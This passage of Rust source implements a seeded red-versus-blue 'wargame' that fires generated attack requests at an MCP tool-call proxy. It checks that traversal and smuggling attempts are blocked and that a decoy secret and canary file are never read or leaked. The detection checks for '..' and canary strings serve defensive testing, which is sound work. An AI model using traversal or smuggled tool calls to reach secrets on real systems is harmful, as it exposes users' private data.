        .context("waiting for the real proxy + child process")?;
    let stderr = String::from_utf8_lossy(&output.stderr);
    if !output.status.success() {
        bail!(
            "child wargame: real proxy exited with {}: {}",
            output.status,
            truncate_for_log(&stderr)
        );
    }

    let mut started = false;
    let mut canary_read = false;
    let mut received_tools_calls = 0usize;
    let mut hostile_reached_child = 0usize;
    let mut benign_control_reached_child = false;
    let mut canary_leaked_in_received_log = false;
    if let Ok(log_text) = std::fs::read_to_string(&child_log) {
        for line in log_text.lines() {
            let Ok(event) = serde_json::from_str::<Value>(line) else {
                continue;
            };
            match event.get("event").and_then(Value::as_str) {
                Some("started") => started = true,
                Some("canary_read") => canary_read = true,
                Some("received") => {
                    let raw = event.get("raw").and_then(Value::as_str).unwrap_or("");
                    let method = event.get("method").and_then(Value::as_str).unwrap_or("");
                    let mentions = event
                        .get("mentions_canary")
                        .and_then(Value::as_bool)
                        .unwrap_or(false);
                    let hostile = event.get("id").is_some_and(|id| hostile_ids.contains(id));
                    if hostile || mentions || raw.contains("secret-canary") || raw.contains("..") {
                        hostile_reached_child += 1;
                    }
                    if raw.contains("QAT-WARGAME-CANARY") {
                        canary_leaked_in_received_log = true;
                    }
                    if method == "tools/call" {
                        received_tools_calls += 1;
                        if raw.contains("notes/todo.txt") && !raw.contains("..") {
                            benign_control_reached_child = true;
                        }
                    }
                }
                _ => {}
            }
        }
    }
    let proxy_proof_verified = std::fs::read_to_string(&proxy_proof)
        .ok()
        .and_then(|raw| SijillBundle::verify_json(&raw).ok())
        .map(|bundle| bundle.verify().is_ok())
        .unwrap_or(false);

    let ok = started
        && !canary_read
        && hostile_reached_child == 0
        && !canary_leaked_in_received_log
        && benign_control_reached_child
        && proxy_proof_verified
        && received_tools_calls == 1;
    Ok(json!({
        "child_process": true,
        "child_server": "qat wargame-child (real stdio MCP child)",
        "transport": "real qat proxy stdin/stdout pipe (qat proxy --auto-scope -- qat wargame-child)",
        "requests_sent": lines.len(),
        "hostile_sent": hostile_sent,
        "child_received": if started { received_tools_calls } else { 0 },
        "child_tools_calls": received_tools_calls,
        "hostile_reached_child": hostile_reached_child,
        "benign_control_reached_child": benign_control_reached_child,
        "canary_read": canary_read,
        "canary_leaked_in_received_log": canary_leaked_in_received_log,
        "canary_blake3": canary_blake3,
        "canary_path": canary_path.display().to_string(),
        "child_log": child_log.display().to_string(),
        "proxy_proof": proxy_proof.display().to_string(),
        "proxy_proof_verified": proxy_proof_verified,
        "ok": ok
    }))
}

/// Run `qat wargame --iterations N`.
pub fn run_wargame(args: &WargameArgs) -> Result<()> {
    if args.iterations == 0 {
        bail!("--iterations must be at least 1");
    }
    if args.iterations > 10_000 {
        bail!("--iterations must be at most 10000 (each iteration appends a signed ledger record)");
    }
    let seed = parse_seed(&args.seed)?;

    let home = match &args.home {
        Some(path) => path.clone(),
        None => std::env::temp_dir().join(format!("qat-wargame-{}", Uuid::new_v4())),
    };
    std::fs::create_dir_all(&home)
        .with_context(|| format!("creating wargame QAT home {}", home.display()))?;
    let workspace = home.join("workspace");
    std::fs::create_dir_all(workspace.join("notes"))
        .with_context(|| format!("creating wargame workspace {}", workspace.display()))?;
    std::fs::write(
        workspace.join("notes").join("todo.txt"),
        "wargame benign workspace note\n",
    )
    .context("writing the wargame workspace note")?;
    std::fs::write(
        home.join("secret.txt"),
        "QAT-WARGAME-DECOY-SECRET (never allowed to leave the workspace)\n",
    )
    .context("writing the wargame decoy secret")?;

    let runtime = QatRuntime::open(&home)
        .map_err(|error| anyhow!("opening wargame QAT home {}: {error}", home.display()))?;
    let gate = Gate::auto(&workspace)?;
    let session_id = format!("wargame-{}", Uuid::new_v4());

    // A real, signed qat-scope capability token mirroring the auto-scope grant.
    let scope_token = runtime
        .scope
        .mint(MintRequest {
            subject: "qat-wargame-blue".to_string(),
            cidrs: vec!["127.0.0.1/32".to_string(), "::1/128".to_string()],
            domains: vec!["localhost".to_string(), "*.workspace.qat".to_string()],
            processes: Vec::new(),
            binary_sha256: Vec::new(),
            operations: vec![
                "mcp:read".to_string(),
                "mcp:list".to_string(),
                "mcp:recon".to_string(),
            ],
            ttl_secs: 3600,
        })
        .map_err(|error| anyhow!("minting the wargame qat-scope token: {error}"))?;

    let attacks = generate_attacks(seed, args.iterations);
    let digest = vector_digest(&attacks);

    let mut last_node: Option<String> = None;
    let mut attacks_blocked = 0usize;
    let mut escapes = 0usize;
    let mut scope_blocks = 0usize;
    let mut family_stats: BTreeMap<&'static str, (usize, usize)> = FAMILIES
        .iter()
        .map(|family| (*family, (0usize, 0usize)))
        .collect();
    let mut escape_samples: Vec<Value> = Vec::new();

    for (iteration, (family, request)) in attacks.iter().enumerate() {
        let result = blue_check(&gate, &runtime, request);
        let blocked = result.is_blocked();
        let (outcome, blocked_by, scope_note) = match &result {
            BlueResult::Blocked {
                outcome,
                by,
                scope_note,
            } => (outcome.as_ref(), *by, scope_note.clone()),
            BlueResult::Allowed {
                outcome,
                scope_note,
            } => (outcome.as_ref(), "none", scope_note.clone()),
        };

        let entry = family_stats.entry(family).or_insert((0, 0));
        entry.1 += 1;
        let mut attributes = base_iteration_attributes(iteration, family, request, "attack");
        if blocked {
            entry.0 += 1;
            attacks_blocked += 1;
            if blocked_by == "qat-scope" {
                scope_blocks += 1;
            }
        } else {
            escapes += 1;
            if escape_samples.len() < 10 {
                escape_samples.push(json!({
                    "iteration": iteration,
                    "family": family,
                    "request": request,
                    "gate": outcome.map(|outcome| outcome.decision.verdict.as_str()),
                }));
            }
        }
        add_result_attributes(
            &mut attributes,
            outcome,
            blocked,
            blocked_by,
            scope_note.as_deref(),
        );
        let label = if blocked {
            format!("wargame blocked {family} #{iteration}")
        } else {
            format!("wargame ESCAPE {family} #{iteration}")
        };
        let node = record_node(
            &runtime,
            &session_id,
            label,
            attributes,
            last_node.as_deref(),
        )?;
        last_node = Some(node.id);
    }

    // Controls must pass: proves the blue layers are not simply blocking all.
    let controls = control_requests();
    let controls_total = controls.len();
    let mut controls_passed = 0usize;
    for (control_index, (name, request)) in controls.iter().enumerate() {
        let result = blue_check(&gate, &runtime, request);
        let allowed = !result.is_blocked();
        let (outcome, blocked_by, scope_note) = match &result {
            BlueResult::Blocked {
                outcome,
                by,
                scope_note,
            } => (outcome.as_ref(), *by, scope_note.clone()),
            BlueResult::Allowed {
                outcome,
                scope_note,
            } => (outcome.as_ref(), "none", scope_note.clone()),
        };
        if allowed {
            controls_passed += 1;
        }
        let mut attributes =
            base_iteration_attributes(control_index, "control", request, "control");
        attributes.insert("control".to_string(), json!(name));
        add_result_attributes(
            &mut attributes,
            outcome,
            !allowed,
            blocked_by,
            scope_note.as_deref(),
        );
        let label = if allowed {
            format!("wargame control allow {control_index} ({name})")
        } else {
            format!("wargame control FAIL {control_index} ({name})")
        };
        let node = record_node(
            &runtime,
            &session_id,
            label,
            attributes,
            last_node.as_deref(),
        )?;
        last_node = Some(node.id);
    }

    // The fixed field cases: a forwarded one is an escape like any other.
    let field_cases = run_field_cases(&gate, &runtime, seed);
    escapes += field_cases.escaped.len();
    let field_controls_failed = !field_cases.controls_refused.is_empty();

    // Optional REAL child-process phase: spawn `qat proxy` in front of a real
    // stdio MCP child and fire traversal/smuggling payloads through the pipe.
    let child_report = if args.child {
        Some(run_child_wargame(&home, &workspace)?)
    } else {
        None
    };
    let child_failed = child_report
        .as_ref()
        .map(|report| report.get("ok").and_then(Value::as_bool) != Some(true))
        .unwrap_or(false);

    let family_results: Value = family_stats
        .iter()
        .map(|(family, (blocked, total))| {
            (
                family.to_string(),
                json!({"blocked": blocked, "total": total}),
            )
        })
        .collect::<serde_json::Map<String, Value>>()
        .into();

    let mut summary_attributes = BTreeMap::new();
    summary_attributes.insert("kind".to_string(), json!("summary"));
    summary_attributes.insert("version".to_string(), json!(WARGAME_VERSION));
    summary_attributes.insert("iterations".to_string(), json!(args.iterations));
    summary_attributes.insert("seed".to_string(), json!(format!("0x{seed:016x}")));
    summary_attributes.insert("families".to_string(), json!(FAMILIES));
    summary_attributes.insert("family_results".to_string(), family_results.clone());
    summary_attributes.insert("attacks_blocked".to_string(), json!(attacks_blocked));
    summary_attributes.insert("escapes".to_string(), json!(escapes));
    summary_attributes.insert("controls_total".to_string(), json!(controls_total));
    summary_attributes.insert("controls_passed".to_string(), json!(controls_passed));
    summary_attributes.insert("scope_layer_blocks".to_string(), json!(scope_blocks));
    summary_attributes.insert("vector_digest".to_string(), json!(digest));
    summary_attributes.insert("scope_token_id".to_string(), json!(scope_token.id));
    summary_attributes.insert(
        "blue_layers".to_string(),
        json!([
            "proxy::screen_message (T0 qat-brain + workspace path guard)",
            "qat-scope signed token (mcp:read|mcp:list|mcp:recon)"
        ]),
    );
    summary_attributes.insert("escape_samples".to_string(), json!(escape_samples));
    summary_attributes.insert("field_cases".to_string(), field_cases.to_json());
    summary_attributes.insert("child_process".to_string(), json!(args.child));
    if let Some(child) = &child_report {
        summary_attributes.insert("child".to_string(), child.clone());
        summary_attributes.insert(
            "child_requests".to_string(),
            child.get("requests_sent").cloned().unwrap_or(Value::Null),
        );
        summary_attributes.insert(
            "child_hostile_sent".to_string(),
            child.get("hostile_sent").cloned().unwrap_or(Value::Null),
        );
        summary_attributes.insert(
            "child_hostile_reached".to_string(),
            child
                .get("hostile_reached_child")
                .cloned()
                .unwrap_or(Value::Null),
        );
        summary_attributes.insert(
            "child_canary_read".to_string(),
            child.get("canary_read").cloned().unwrap_or(Value::Null),
        );
        summary_attributes.insert(
            "child_proxy_proof".to_string(),
            child.get("proxy_proof").cloned().unwrap_or(Value::Null),
        );
        summary_attributes.insert(
            "child_log".to_string(),
            child.get("child_log").cloned().unwrap_or(Value::Null),
        );
    }
    summary_attributes.insert(
        "honesty".to_string(),
        json!("finite seeded vector set; zero escapes here is not a proof of zero escapes in the universe"),
    );
    let summary_label = format!(
        "wargame summary: {attacks_blocked}/{} blocked, {escapes} escape(s), {controls_passed}/{controls_total} controls",
        args.iterations
    );
    record_node(
        &runtime,
        &session_id,
        summary_label,
        summary_attributes,
        last_node.as_deref(),
    )?;

    let integrity = runtime
        .ledger
        .verify()
        .map_err(|error| anyhow!("verifying the wargame ledger: {error}"))?;
    if !integrity.valid {
        bail!(
            "wargame ledger integrity verification failed: {}",
            integrity.issues.join("; ")
        );
    }

    let proof_path = args
        .proof_out
        .clone()
        .unwrap_or_else(|| PathBuf::from(DEFAULT_WARGAME_PROOF));
    let proof = write_and_verify_proof(&runtime, &proof_path)?;

    let failed =
        escapes > 0 || controls_passed != controls_total || field_controls_failed || child_failed;
    let summary = json!({
        "tool": "qat-wargame",
        "version": WARGAME_VERSION,
        "crate_version": env!("CARGO_PKG_VERSION"),
        "iterations": args.iterations,
        "seed": format!("0x{seed:016x}"),
        "families": FAMILIES,
        "family_results": family_results,
        "attacks_blocked": attacks_blocked,
        "escapes": escapes,
        "escape_samples": escape_samples,
        "controls_total": controls_total,
        "controls_passed": controls_passed,
        "scope_layer_blocks": scope_blocks,
        "vector_digest": digest,
        "field_cases": field_cases.to_json(),
        "child_process": args.child,
        "child": child_report,
        "ledger_records": proof.records,
        "proof": {
            "path": proof.path.display().to_string(),
            "head": proof.head,
            "verified": proof.verified,
        },
        "ok": !failed,
    });

    if args.json {
        println!("{}", serde_json::to_string_pretty(&summary)?);
    } else {
        let mut receipt = Receipt::new("QAT · WARGAME RECEIPT");
        receipt.subtitle(format!(
            "red-vs-blue · deterministic seeded attack vectors v{WARGAME_VERSION} · qat v{}",
            env!("CARGO_PKG_VERSION")
        ));
        receipt.divider();
        receipt.row("iterations", args.iterations.to_string());
        receipt.row("seed", format!("0x{seed:016x}"));
        receipt.row("families", FAMILIES.join(" · "));
        receipt.row("vector digest", digest.clone());
        receipt.divider();
        receipt.row(
            "attacks blocked",
            format!("{attacks_blocked}/{}", args.iterations),
        );
        receipt.row(
            "escapes",
            if escapes == 0 {
                "0".to_string()
            } else {
                format!("{escapes}  (FAIL)")
            },
        );
        receipt.row(
            "controls",
            format!("{controls_passed}/{controls_total} allowed"),
        );
        receipt.row("scope-layer blocks", scope_blocks.to_string());
        receipt.row(
            "field cases",
            format!(
                "{}/{} blocked · {}/{} ordinary calls allowed",
                field_cases.blocked(),
                field_cases.total,
                field_cases.controls_passed(),
                field_cases.controls_total
            ),
        );
        if let Some(child) = &child_report {
            receipt.row(
                "child process",
                format!(
                    "REAL stdio child · {} hostile sent · {} reached child · canary read={}",
                    child["hostile_sent"], child["hostile_reached_child"], child["canary_read"]
                ),
            );
        }
        receipt.row(
            "blue layers",
            "proxy screen (T0 qat-brain + workspace guard) + qat-scope token mcp:read|list|recon",
        );
        receipt.divider();
        receipt.row("proof", proof.path.display().to_string());
        receipt.row("proof head", proof.head.clone());
        receipt.row("ledger", format!("{} observed record(s)", proof.records));
        receipt.row("proof status", "offline verification PASSED");
        receipt.divider();
        receipt.note("sealed · Ed25519 ledger signature + BLAKE3 chain + signed Sijill proof");
        receipt.note("honest scope: finite seeded vector set; zero escapes here is not a proof of zero escapes in the universe");
        if escapes > 0 {
            receipt.note(format!(
                "FAILED: {escapes} attack(s) were allowed — see the signed ledger and escape samples"
            ));
        }
        if controls_passed != controls_total {
            receipt.note(format!(
                "FAILED: only {controls_passed}/{controls_total} benign controls were allowed"
            ));
        }
        for name in &field_cases.escaped {
            receipt.note(format!("FAILED: field case allowed — {name}"));
        }
        for name in &field_cases.controls_refused {
            receipt.note(format!("FAILED: ordinary call refused — {name}"));
        }
        if child_failed {
            receipt.note(
                "FAILED: the real child-process wargame failed (payload reached child or canary read)",
            );
        }
        print!("{}", receipt.render());
    }

    if escapes > 0 {
        bail!(
            "wargame FAILED: {escapes} of {} attack vector(s) escaped the blue layers (see signed ledger/proof)",
            args.iterations + field_cases.total
        );
    }
    if controls_passed != controls_total {
        bail!(
            "wargame FAILED: only {controls_passed}/{controls_total} benign controls were allowed (policy is over-blocking)"
        );
    }
    if field_controls_failed {
        bail!(
            "wargame FAILED: ordinary text in unknown fields was refused (policy is over-blocking): {}",
            field_cases.controls_refused.join(", ")
        );
    }
    if child_failed {
        bail!(
            "wargame FAILED: the real child-process wargame failed (see child_process record in the proof)"
        );
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn seed_parsing_accepts_decimal_and_hex() {
        assert_eq!(parse_seed("42").expect("decimal"), 42);
        assert_eq!(parse_seed("0x2a").expect("hex"), 42);
        assert_eq!(parse_seed("0X51A71200").expect("hex"), 0x51A7_1200);
        assert!(parse_seed("not-a-seed").is_err());
        assert!(parse_seed("0x").is_err());
    }

    #[test]
    fn rng_is_deterministic_and_seed_sensitive() {
        let mut first = Rng::new(0x51A7_1200);
        let mut second = Rng::new(0x51A7_1200);
        let mut other = Rng::new(0x51A7_1201);
        let a: Vec<u64> = (0..8).map(|_| first.next()).collect();
        let b: Vec<u64> = (0..8).map(|_| second.next()).collect();
        let c: Vec<u64> = (0..8).map(|_| other.next()).collect();
        assert_eq!(a, b);
        assert_ne!(a, c);
    }

    #[test]
    fn generated_attacks_are_deterministic_and_cover_four_families() {
        let first = generate_attacks(0x51A7_1200, 16);
        let second = generate_attacks(0x51A7_1200, 16);
        assert_eq!(vector_digest(&first), vector_digest(&second));
        assert_ne!(
            vector_digest(&first),
            vector_digest(&generate_attacks(0x51A7_1201, 16))
        );
        for family in FAMILIES {
            assert_eq!(
                first.iter().filter(|(name, _)| *name == family).count(),
                4,
                "family {family} should appear four times in 16 iterations"
            );
        }
        // Every vector is a tools/call request or a batch/array (never a benign method).
        for (_, request) in &first {
            let is_batch = request.is_array();
            let method = request.get("method").and_then(Value::as_str).unwrap_or("");
            assert!(
                is_batch
                    || method
                        .trim_matches(|ch: char| ch.is_whitespace() || ch.is_control())
                        .eq_ignore_ascii_case("tools/call"),
                "attack vector is not a tools/call: {request}"
            );
        }
    }

    #[test]
    fn field_cases_are_all_blocked_and_the_reason_names_the_field() {
        let dir = std::env::temp_dir().join(format!("qat-wargame-fields-{}", Uuid::new_v4()));
        std::fs::create_dir_all(dir.join("notes")).expect("create dirs");
        std::fs::write(dir.join("notes").join("todo.txt"), "note\n").expect("write note");
        let gate = Gate::auto(&dir).expect("gate");
        for (name, request) in field_attacks(0x51A7_1200) {
            let Screen::Blocked { outcome, .. } = screen_message(&gate, &request) else {
                panic!("field case {name} was forwarded");
            };
            let reason = outcome.blocking_summary();
            assert!(
                reason.starts_with("argument: field `"),
                "field case {name}: {reason}"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn control_requests_are_benign_and_allowed_by_the_gate() {
        let dir = std::env::temp_dir().join(format!("qat-wargame-controls-{}", Uuid::new_v4()));
        std::fs::create_dir_all(dir.join("notes")).expect("create dirs");
        std::fs::write(dir.join("notes").join("todo.txt"), "note\n").expect("write note");
        let gate = Gate::auto(&dir).expect("gate");
        for (name, request) in control_requests().into_iter().chain(field_controls()) {
            let screen = screen_message(&gate, &request);
            assert!(
                matches!(screen, Screen::Forward(_)),
                "control {name} must be forwarded, got {screen:?}"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }
}
